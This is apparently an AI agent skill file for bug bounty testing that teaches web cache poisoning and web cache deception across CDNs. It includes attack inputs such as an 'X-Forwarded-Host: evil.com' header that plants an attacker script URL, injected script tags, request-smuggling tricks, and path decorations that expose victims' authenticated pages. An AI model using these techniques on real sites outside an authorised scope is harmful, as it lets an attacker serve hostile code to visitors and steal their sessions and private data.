---
name: cache-poisoning
description: Cache poisoning: header keys, deception, CDN behaviors
version: 0.1.0
author: 0xzyd
license: MIT
platforms: [linux, macos, burp]
metadata:
  hermes:
    tags: [web-exploitation, cache, cdn, xss, bugbounty]
    related_skills: [web-exploitation, host-header-attacks, xss-deepdive, bug-bounty-reporting]
---

# Cache Poisoning & Web Cache Deception

Web caches (CDN edge, reverse proxy, browser-adjacent) store responses keyed on a subset of the request. When the cache key omits inputs that change the response (unkeyed headers, normalized paths), attacker-controlled input gets cached and served to other users — cache poisoning. When keyed inputs cause sensitive responses to be stored under a URL other users can fetch — web cache deception. Both turn one crafted request into impact on every subsequent visitor.

## When to Use

- Target sits behind a CDN or caching proxy (Akamai, Cloudflare, Fastly, CloudFront, Varnish, Nginx cache).
- Responses carry caching headers: `Age`, `X-Cache: hit/miss`, `CF-Cache-Status`, `X-Cacheable`, `CDN-Cache-Control`, `Surrogate-Key`, `X-Served-By`, `Via`.
- Same URL returns different timing/headers across repeated requests (first slow `miss`, then fast `hit`).
- Reflected inputs appear in responses (headers echoed into redirect `Location`, links, canonical tags) or path normalization quirks are visible.
- Hunting for stored XSS without any sink in your own account: a poisoned cache is stored XSS on a URL you don't own.

## Procedure

1. **Detect and fingerprint the cache.**
   Repeat a request 3–5 times and diff headers/timing: `Age`, `X-Cache`, `CF-Cache-Status`, `Server`, `X-Served-By`, `Via` reveal the vendor. Note which paths are cached (static assets vs HTML) and default TTL via `Cache-Control`/`Age` deltas.
   *Check:* You can name the cache layer and say which URL patterns get `X-Cache: hit` on second request.

2. **Map the cache key vs unkeyed inputs.**
   Use Burp Param Miner (`Param Miner` → guess headers/params) to enumerate unkeyed headers. For each candidate (e.g. `X-Forwarded-Host`, `X-Forwarded-Proto`, `X-Original-URL`, `X-Rewrite-URL`, `X-Forwarded-Scheme`), send request with a unique marker value and check whether the response reflects it while `X-Cache` stays `hit` on replay (reflected but unkeyed = poisoning primitive). Compare with tools like `webcachebruteforcer` / param-miner output.
   *Check:* At least one header or param is reflected in the response yet excluded from the cache key (replay still hits cache with your marker inside).

3. **Poison with a payload aimed at other users.**
   Classic moves:
   - Header reflected into `Location` on redirect → inject `Location: https://evil` or `javascript:` (open redirect cache-poisoned).
   - `X-Forwarded-Host: evil.com` when the app builds resource URLs from it → poison `<script src="https://evil.com/x.js">` into the cached page.
   - Header value reflected into HTML → inject `<script>alert(1)</script>` (stored-at-cache XSS).
   - Fat GET: smuggle via `Content-Length` / `Transfer-Encoding` mismatch or header folding so a second request's response gets cached under the first's key.
   Keep payload valid for *any* visitor, not just your session.
   *Check:* Fresh request (new session, new connection) to the same URL returns your payload while `X-Cache: hit`.

4. **Web cache deception (WCD).**
   Trick the cache into storing a *victim's authenticated response* under a URL you can fetch: append cacheable extensions or path tricks to sensitive endpoints — `/settings/profile.css`, `/settings/profile.js`, `/api/user;.css`, `/account/%2e%2e/profile`, trailing `/`, `?x=1.css` — whichever normalization the origin strips and the cache keys on. Send the tricked link to a victim (or test with your own session), then fetch that URL unauthenticated.
   *Check:* Unauthenticated GET of the decorated URL returns the victim's sensitive body (your test session's PII in the lab).

5. **Tune per-CDN behavior.**
   - **Akamai:** often keys on full path + query; try `pragma`/host normalization, header `X-Akamai-*` hints, and check `X-Cache: TCP_HIT/MISS`.
   - **Cloudflare:** `Cache-Control`/`CF-Cache-Status`; cache key configurable per zone — sort/format query params, drop `utm_*`, ignore query, or include headers depending on config.
   - **Fastly:** `Surrogate-Key`/`Surrogate-Control` headers and VCL vary rules; try `X-Forwarded-Host` and edge-side-includes if ESI enabled.
   Adjust payloads/keys to the vendor's normalization (e.g. case-insensitive headers, query sorting) or the poison won't replay.
   *Check:* Poison reproduces with knowledge of the actual cache-key config, not by luck.

6. **Confirm real victim impact.**
   Repeat step 3/4 verification from a completely fresh session/IP (or ask a collaborator to load the URL). Confirm the poisoned/deceptive response is served to a non-attacker, capture screenshots and raw HTTP for the report, and note TTL so you can state how long the payload lives.
   *Check:* A session that never sent your malicious request receives the poisoned/cached sensitive response.

## Pitfalls

- Reflected ≠ unkeyed: if replaying returns your marker, the header is probably part of the key — you only poisoned yourself. Verify with a *different* session/connection.
- Self-cache pollution: your own browser/proxy may mask hits; use `curl -H 'Cache-Control: no-cache'` or a clean client, and vary cache-buster params for the negative test only.
- `Cache-Control: no-store` on sensitive pages kills WCD — check origin headers before claiming impact.
- CDN path normalization differs (`;` stripping, `%2e` decoding, case folding) — the trick that works on Cloudflare may 404 on Akamai.
- Poisoned caches expire: a payload proving impact at test time may be gone when triaged; state TTL and offer re-poison steps in the report.
- Don't poison high-traffic landing pages with disruptive payloads in production targets — use a harmless `<script>console.log(1)</script>`-style marker and low-traffic URLs.
- Some caches only cache on explicit `Cache-Control: max-age` from origin — no origin directive, no cache.

## Verification (MANDATORY)

1. **Fresh reproduce:** Rerun the full chain from a brand-new session (new incognito/IP/curl process) and capture raw request + response showing the poisoned payload or leaked sensitive body with cache-hit headers. Save output to disk.
2. **Negative control:** Send the same request *without* the malicious header/path and confirm the clean response is cached/served — proves your input (not normal app behavior) causes the effect.
3. **Artifact check after 60 seconds:** Wait ≥60s, then re-request the poisoned URL fresh again. Caching makes both false positives (your own session hit) and false negatives (payload already expired/evicted) common — verify the payload persists or document the TTL observed.
4. **Verdict:** Record `CONFIRMED` only if fresh-session reproduction + negative control + 60s recheck all pass. Mark `REJECTED` otherwise and DELETE the rejected payload/poisoned entry or the crafted PoC artifacts so nothing attacker-controlled lingers on shared infrastructure.

## Handoff

- Poisoned page executing attacker JS → escalate impact with **xss-deepdive** (session theft, DOM sinks reachable from cached HTML).
- Unkeyed `X-Forwarded-Host`/`X-Original-URL` primitives overlap with SSRF/routing abuse → **host-header-attacks**.
- Write up victim impact, TTL, and re-poison instructions per **bug-bounty-reporting**.
